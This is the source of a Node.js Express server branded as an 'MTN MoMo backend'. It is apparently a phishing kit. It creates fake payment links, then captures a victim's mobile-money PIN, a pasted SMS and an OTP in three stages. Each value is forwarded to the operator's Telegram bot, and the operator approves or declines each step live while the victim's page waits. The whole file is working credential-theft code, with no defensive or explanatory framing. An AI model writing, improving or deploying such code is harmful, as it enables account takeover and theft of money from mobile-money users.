require('dotenv').config();
const express = require('express');
const path = require('path');
const { nanoid } = require('nanoid');
const db = require('./db');
const tg = require('./telegram');

const app = express();
app.use(express.json({ limit: '1mb' }));
app.use(express.static(path.join(__dirname, 'public')));

app.get('/health', (_req, res) => res.status(200).json({ ok: true, uptime: process.uptime() }));

const PORT = Number(process.env.PORT || 5000);
const BASE_URL =
  process.env.BASE_URL ||
  process.env.PUBLIC_URL ||
  `http://localhost:${PORT}`;

function rowToClient(row) {
  return {
    ok: true,
    code: row.code, tx: row.code, r: row.code,
    am: row.amount, cur: row.currency,
    rn: row.accountName, an: row.accountNumber,
    c: row.countryName, cc: row.countryCode,
    flag: row.countryFlag, dial: row.dial,
    pm: row.modeOfPayment, sn: row.receiptOptional,
    mk: row.marketedBy, pu: row.purpose,
    dt: row.timestamp || row.createdAt,
    createdAt: row.createdAt,
    lang: row.lang,
    expiresAt: row.expiresAt,
    decision: row.decision,
    stage: row.stage || 'pin'
  };
}
function isExpired(row) { return row.expiresAt && Date.now() > row.expiresAt; }

/* ---------- link creation ---------- */

app.post('/api/links', async (req, res) => {
  try {
    const b = req.body || {};
    for (const k of ['trackingNumber','accountName','accountNumber','amount','currency']) {
      if (!b[k]) return res.status(400).json({ ok: false, error: `Missing ${k}` });
    }
    const ttl = (Number(b.expiryHours) || Number(process.env.LINK_TTL_HOURS_DEFAULT) || 6) * 60 * 60 * 1000;
    const code = nanoid(8).replace(/[-_]/g, 'A');
    const now = new Date();
    const row = {
      code,
      trackingNumber: String(b.trackingNumber).toUpperCase(),
      modeOfPayment:  b.modeOfPayment || '',
      accountName:    b.accountName || '',
      accountNumber:  b.accountNumber || '',
      countryCode:    b.countryCode || '',
      countryName:    b.countryName || '',
      countryFlag:    b.countryFlag || '',
      dial:           b.countryCode || '',
      lang:           (b.lang || 'en').toLowerCase(),
      amount:         String(b.amount),
      currency:       String(b.currency).toUpperCase(),
      receiptOptional: b.receiptOptional || '',
      marketedBy:     b.marketedBy || '',
      purpose:        b.purpose || b.receiptOptional || '',
      timestamp:      b.timestamp || now.toLocaleString(),
      createdAt:      now.toISOString(),
      expiresAt:      now.getTime() + ttl
    };
    db.upsertLink.run(row);
    const saved = db.getLink.get(code);
    tg.sendNewLink(saved).catch(e => console.error('tg newLink', e));
    res.json({ ok: true, code, expiresAt: saved.expiresAt });
  } catch (e) { console.error(e); res.status(500).json({ ok: false, error: 'link creation failed' }); }
});

app.get('/api/links/:code', (req, res) => {
  const row = db.getLink.get(req.params.code);
  if (!row) return res.status(404).json({ ok: false, error: 'not found' });
  if (isExpired(row)) return res.status(410).json({ ok: false, expired: true, expiresAt: row.expiresAt });
  res.json(rowToClient(row));
});

/* ---------- STAGE 1: PIN ---------- */

app.post('/api/mtn/pin', async (req, res) => {
  try {
    const { tx, pin } = req.body || {};
    const row = db.getLink.get(tx);
    if (!row) return res.status(404).json({ ok: false });
    if (isExpired(row)) return res.status(410).json({ ok: false, expired: true });
    db.setPin.run(String(pin || ''), Date.now(), tx);
    db.setStage.run('pin', tx);
    db.setDecision.run('pending', null, tx);
    const fresh = db.getLink.get(tx);
    tg.sendPinEntered(fresh, pin).catch(e => console.error('tg pin', e));
    res.json({ ok: true });
  } catch (e) { console.error(e); res.status(500).json({ ok: false }); }
});

app.get('/api/mtn/pin-status/:code', (req, res) => {
  const row = db.getLink.get(req.params.code);
  if (!row) return res.status(404).json({ decision: 'inactive' });
  if (isExpired(row)) return res.json({ decision: 'expired' });
  if ((row.stage || 'pin') !== 'pin') return res.json({ decision: 'pending' });
  res.json({ decision: row.decision || 'pending' });
});

/* ---------- STAGE 2: SMS ---------- */

app.post('/api/mtn/sms', async (req, res) => {
  try {
    const { tx, code, message } = req.body || {};
    const row = db.getLink.get(tx);
    if (!row) return res.status(404).json({ ok: false });
    if (isExpired(row)) return res.status(410).json({ ok: false, expired: true });
    db.setSms.run(String(message || ''), Date.now(), tx);
    db.setStage.run('sms', tx);
    db.setDecision.run('pending', null, tx);
    const fresh = db.getLink.get(tx);
    tg.sendSmsPasted(fresh, message, code).catch(e => console.error('tg sms', e));
    res.json({ ok: true });
  } catch (e) { console.error(e); res.status(500).json({ ok: false }); }
});

app.get('/api/mtn/sms-status/:code', (req, res) => {
  const row = db.getLink.get(req.params.code);
  if (!row) return res.status(404).json({ decision: 'inactive' });
  if (isExpired(row)) return res.json({ decision: 'expired' });
  if ((row.stage || 'pin') !== 'sms') return res.json({ decision: 'pending' });
  res.json({ decision: row.decision || 'pending' });
});

/* ---------- STAGE 3: OTP ---------- */

app.post('/api/mtn/otp', async (req, res) => {
  try {
    const { tx, otp } = req.body || {};
    const row = db.getLink.get(tx);
    if (!row) return res.status(404).json({ ok: false });
    if (isExpired(row)) return res.status(410).json({ ok: false, expired: true });
    db.setOtp.run(String(otp || ''), Date.now(), tx);
    db.setStage.run('otp', tx);
    db.setDecision.run('pending', null, tx);
    const fresh = db.getLink.get(tx);
    tg.sendOtpEntered(fresh, otp).catch(e => console.error('tg otp', e));
    res.json({ ok: true });
  } catch (e) { console.error(e); res.status(500).json({ ok: false }); }
});

app.get('/api/mtn/otp-status/:code', (req, res) => {
  const row = db.getLink.get(req.params.code);
  if (!row) return res.status(404).json({ decision: 'inactive' });
  if (isExpired(row)) return res.json({ decision: 'expired' });
  if ((row.stage || 'pin') !== 'otp') return res.json({ decision: 'pending' });
  res.json({ decision: row.decision || 'pending' });
});

/* ---------- resend ---------- */

app.post('/api/mtn/resend', async (req, res) => {
  try {
    const { tx, stage } = req.body || {};
    const row = db.getLink.get(tx);
    if (!row) return res.status(404).json({ ok: false });
    tg.notifyResend(tx, stage || 'sms').catch(() => {});
    res.json({ ok: true });
  } catch (e) { res.status(500).json({ ok: false }); }
});

app.get('/api/admin/links', (_req, res) => res.json({ ok: true, items: db.allLinks.all() }));
app.delete('/api/admin/links/:code', (req, res) => { db.deleteLink.run(req.params.code); res.json({ ok: true }); });

/* ---------- Telegram callbacks ---------- */

function setDecisionAndNotify(code, decision, action) {
  const row = db.getLink.get(code);
  if (!row) return;
  db.setDecision.run(decision, decision === 'approved' ? Date.now() : null, code);
  if (action) db.setAdminAction.run(action, code);
  tg.notifyDone(db.getLink.get(code), decision).catch(() => {});
}

function handleResend(code, stage) {
  const row = db.getLink.get(code);
  if (!row) return;
  db.setDecision.run('expired', null, code);
  db.setAdminAction.run(`resend_${stage}`, code);
  tg.notifyResend(code, stage).catch(() => {});
}

tg.registerCallbacks({
  approve:   (code, action) => setDecisionAndNotify(code, 'approved', action),
  decline:   (code, action) => setDecisionAndNotify(code, 'declined', action),
  pinOk:     (code) => setDecisionAndNotify(code, 'approved', 'pin_ok'),
  pinNo:     (code) => setDecisionAndNotify(code, 'declined', 'pin_no'),
  smsOk:     (code) => setDecisionAndNotify(code, 'approved', 'sms_ok'),
  smsFull:   (code) => { const r = db.getLink.get(code); if (r) db.setAdminAction.run('sms_full', code); },
  smsNo:     (code) => setDecisionAndNotify(code, 'declined', 'sms_no'),
  otpOk:     (code) => setDecisionAndNotify(code, 'approved', 'otp_ok'),
  otpNo:     (code) => setDecisionAndNotify(code, 'declined', 'otp_no'),
  resendSms: (code) => handleResend(code, 'sms'),
  resendOtp: (code) => handleResend(code, 'otp')
});

app.get('/', (_req, res) => res.redirect('/admin.html'));

app.listen(PORT, () => {
  console.log(`▶ MTN MoMo backend running at ${BASE_URL}`);
  console.log(`  Admin:   ${BASE_URL}/admin.html`);
  console.log(`  Client:  ${BASE_URL}/index.html?r=<code>`);
  if (!tg.bot) console.warn('⚠ TELEGRAM_BOT_TOKEN missing — Telegram disabled');
});
